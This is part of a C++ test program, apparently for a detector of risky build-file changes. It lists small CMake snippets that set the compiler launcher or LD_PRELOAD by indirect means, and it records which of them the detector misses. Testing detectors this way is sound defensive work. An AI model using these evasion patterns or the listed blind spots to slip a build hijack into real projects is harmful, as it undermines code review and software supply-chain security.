    {"launcher by execute_process", {{"CMakeLists.txt", "execute_process(COMMAND uname OUTPUT_VARIABLE X)"}}, {{"CMakeLists.txt", "execute_process(COMMAND uname OUTPUT_VARIABLE CMAKE_C_COMPILER_LAUNCHER)"}}},
    {"launcher by cmake_path", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "cmake_path(SET CMAKE_C_COMPILER_LAUNCHER x)"}}},
    {"launcher by separate_arguments", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "separate_arguments(CMAKE_C_COMPILER_LAUNCHER UNIX_COMMAND \"x y\")"}}},
    {"launcher by list TRANSFORM", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "list(TRANSFORM A APPEND x OUTPUT_VARIABLE CMAKE_C_COMPILER_LAUNCHER)"}}},
    {"launcher by get_property", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "get_property(CMAKE_C_COMPILER_LAUNCHER GLOBAL PROPERTY X)"}}},
    {"launcher by set_property CACHE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set_property(CACHE CMAKE_C_COMPILER_LAUNCHER PROPERTY VALUE x)"}}},
    {"launcher by foreach variable itself", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "foreach(CMAKE_C_COMPILER_LAUNCHER x)\nadd_executable(a a.c)\nendforeach()"}}},
    {"launcher by string JOIN", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(JOIN \"\" CMAKE_C_COMPILER_LAUNCHER x y)"}}},
    {"launcher by string TOLOWER", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(TOLOWER X CMAKE_C_COMPILER_LAUNCHER)"}}},
    {"launcher by string REPLACE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(REPLACE a b CMAKE_C_COMPILER_LAUNCHER \"xa\")"}}},
    {"launcher by file STRINGS", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(STRINGS a.txt CMAKE_C_COMPILER_LAUNCHER)"}}},
    {"launcher by file GLOB", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(GLOB CMAKE_C_COMPILER_LAUNCHER tools/*)"}}},
    {"launcher by load_cache", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "load_cache(b READ_WITH_PREFIX \"\" CMAKE_C_COMPILER_LAUNCHER)"}}},
    {"launcher by find_file", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "find_file(CMAKE_C_COMPILER_LAUNCHER x)"}}},
    {"launcher by cmake_parse_arguments", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(f)\ncmake_parse_arguments(CMAKE_C \"\" \"COMPILER_LAUNCHER\" \"\" ${ARGN})\nadd_executable(a a.c)\nendfunction()\nf(COMPILER_LAUNCHER x)"}}},
    {"env by string", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(CONCAT V x)\nset(ENV{LD_PRELOAD} ${V})"}}},
};
const char* outcome(const Report& r) {
    if (!r.findings.empty()) return "found";
    if (!r.packages.empty()) return "named";
    return !r.settings.empty() || !r.fileWork.empty() || !r.conditions.empty() || !r.switched.empty() || !r.versions.empty() || !r.tools.empty() || !r.moved.empty() || !r.scripts.empty() || !r.libraries.empty() || !r.beyond.empty() ? "listed" : "missed";
}
int tryTricks() {
    // these are known, the README says so
    const std::map<std::string, std::string> known{{"package that is only downloaded", "named"}, {"package in a list", "named"}, {"build files of a package that were left out", "listed"}, {"preset that was switched off", "listed"},
        {"folder of the repository where nothing looked for plug-ins", "listed"}, {"plug-in with a command that another plug-in switches on", "listed"},
        {"library function of CMake that runs things", "missed"}, {"run command", "missed"},
        {"event switched on", "listed"}, {"condition switched on", "listed"}, {"target hooked into the build", "listed"},
        {"option turned on", "listed"}, {"return() taken away", "listed"}, {"loop that never ran", "listed"}, {"folder that nothing used", "listed"}, {"target that another one depends on", "listed"},
        {"target no longer left out", "listed"}, {"function called by its name in a string", "listed"}, {"target called by another", "listed"}, {"targets file that nothing imported", "listed"},
        {"version of a package in Directory.Packages.props", "listed"}, {"version of a package in a property", "listed"}, {"version of a package for one project", "listed"},
        {"version of a tool that is only restored", "listed"}, {"module out of an archive", "listed"}, {"value that a later one covered", "listed"}, {"function that find_program asks", "listed"},
        {"other source for a program the build runs", "listed"}, {"target of a build preset", "listed"}, {"target for the case of an error", "listed"}, {"target started by the MSBuild task", "listed"},
        {"source of a library in a program the build runs", "listed"}, {"two values in another order", "listed"}, {"value of the cache uncovered by unset()", "listed"}, {"command in a text file that changed", "listed"}, {"script without an ending that changed", "listed"},
        {"options in a file that changed", "listed"}, {"source of a program the build runs, changed", "listed"}, {"makefile that changed", "listed"}, {"command in a text file of a project", "listed"},
        {"package source that was switched off", "listed"}, {"another commit for the same version", "listed"},
        {"script phase that no target had", "listed"}, {"script that a phase starts, changed", "listed"}, {"another version of a package", "listed"}, {"another commit for all packages", "listed"},
        {"target that another one depends on, in Xcode", "listed"}, {"Swift package", "named"}, {"another address for a Swift package", "named"}, {"package in a feature", "named"},
        {"settings for Doxygen that changed", "listed"}, {"package for a Swift package", "named"}, {"package from a registry", "named"},
        {"C# file that is run, changed", "listed"}, {"project that is run, changed", "listed"}, {"project that is run by CMake, changed", "listed"}, {"analyzer that the build makes, changed", "listed"}, {"code of a task in another file, changed", "listed"},
        {"object files of a library in a program, changed", "listed"}, {"library under a second name in a program, changed", "listed"}, {"library for the build tree in a program, changed", "listed"}, {"library for every program, changed", "listed"},
        {"source in a property of a program, changed", "listed"}, {"library in a property of a program, changed", "listed"},
        {"project that a solution did not have", "listed"}, {"project that a new solution format did not have", "listed"}, {"project that a solution did not build", "listed"}, {"project that a new solution format did not build", "listed"},
        {"project that a workspace did not have", "listed"}, {"patch for a package, changed", "listed"}, {"plug-in with a command that a project did not have", "listed"}, {"plug-in with a command that a project had switched off", "listed"},
        {"project that is run in its folder, changed", "listed"}, {"project that is run, behind a colon, changed", "listed"}, {"plug-in that no longer waits for a project", "listed"},
        {"target of another project that nothing named", "listed"}, {"target of a referenced project that nothing named", "listed"}, {"code read from a file, changed", "listed"}, {"other content for a package in the lock file", "listed"},
        {"NuGet package in a property", "named"}, {"package that only the lock file names", "named"}, {"tool for the projects of a folder, the old way", "named"},
        {"package that only the lock file of one project names", "named"}, {"target of a project in another folder, named in a property", "listed"}, {"tool that vcpkg fetches", "found"},
        {"fetched project that nobody asked for", "listed"}, {"fetched project that was left out", "listed"}, {"script for the input of a program, changed", "listed"}, {"target under the name of another", "listed"},
        {"description file for rpm", "missed"}, {"file GENERATE with TARGET property", "missed"}, {"MSBuild: Replace property fn", "missed"}, {"file GLOB dest", "missed"}, {"fetched project that nobody asked for, by the older function", "listed"}};
    std::map<std::string, int> sum;
    int wrong = 0;
    for (auto& t : tricks) {
        Snapshot was, now;
        std::vector<FileChange> changes;
        auto put = [](Snapshot& to, const std::map<std::string, std::string>& files) {
            std::vector<std::string> others;
            for (auto& [p, s] : files) {
                if (fileType(p) == FileType::none) others.push_back(p);
                else to.files.push_back({p, std::make_shared<const Extracted>(extract(p, s))});
            }
            to.others = std::make_shared<const std::vector<std::string>>(std::move(others));
        };
        put(was, t.before);
        put(now, t.after);
        std::vector<std::string> others;
        for (auto& [p, s] : t.after) {
            if (t.before.count(p) && t.before.at(p) == s) continue;
            if (fileType(p) == FileType::none) others.push_back(p);
            else changes.push_back({p, p});
        }
        const Report r = compare(was, now, changes, others);
        const char* o = r.unread.empty() ? outcome(r) : "unread";
        ++sum[o];
        const auto k = known.find(t.what);
        if (o != (k == known.end() ? std::string("found") : k->second)) { ++wrong; std::cout << "NOT EXPECTED: "; }
        std::cout << o << "\t" << t.what << "\n";
    }
    for (auto& [o, n] : sum) std::cerr << o << "\t" << n << "\n";
    return wrong;
}
}  // namespace

int main(int argc, char** argv) {
    if (argc == 1) return tryTricks();
    if (argc < 3) { std::cerr << "misses <repository> <changes of each kind> [seed]\n"; return 2; }
    const size_t wanted = std::stoul(argv[2]);
    dice.seed(argc > 3 ? static_cast<unsigned>(std::stoul(argv[3])) : 1);
    try {
        Git git(argv[1]);
        Snapshot was;
        std::vector<std::string> texts;
        for (auto& f : git.list(git.tree("HEAD"))) {
            if (!startsWith(f.mode, "100") || fileType(f.path) == FileType::none) continue;
            std::string raw = git.blob(f.id);
            auto read = std::make_shared<const Extracted>(extract(f.path, raw));
            if (read->other || !read->error.empty()) continue;
            was.files.push_back({f.path, read});
            texts.push_back(decode(raw).value_or(""));
        }
        std::map<std::string, std::map<std::string, size_t>> table;
        for (auto& kind : kinds) {
            std::vector<size_t> files;
            for (size_t i = 0; i < was.files.size(); ++i) if (fileType(was.files[i].path) == kind.type && texts[i].size() < 300000) files.push_back(i);
            std::shuffle(files.begin(), files.end(), dice);
            size_t done = 0;
            for (size_t i : files) {
                if (done == wanted) break;
                const Text text = kind.change(texts[i]);
                if (!text || *text == texts[i]) continue;
                const std::string& path = was.files[i].path;
                Snapshot now = was;
                now.files[i].read = std::make_shared<const Extracted>(extract(path, *text));
                if (!now.files[i].read->error.empty()) continue;
                const Report r = compare(was, now, {{path, path}}, {});
                const char* result = outcome(r);
                size_t at = 0;
                while (at < text->size() && at < texts[i].size() && (*text)[at] == texts[i][at]) ++at;
                std::cout << kind.name << "\t" << result << "\t" << path << ":" << 1 + std::count(text->begin(), text->begin() + static_cast<long>(at), '\n') << "\t"
                          << printable(tidy(text->substr(at > 60 ? at - 60 : 0, 160))) << "\n";
                ++table[kind.name][result];
                ++done;
            }
        }
        for (auto& [k, v] : table) for (auto& [r, n] : v) std::cerr << argv[1] << "\t" << k << "\t" << r << "\t" << n << "\n";
    } catch (const std::exception& e) {
        std::cerr << argv[1] << ": " << e.what() << "\n";
        return 2;
    }
}
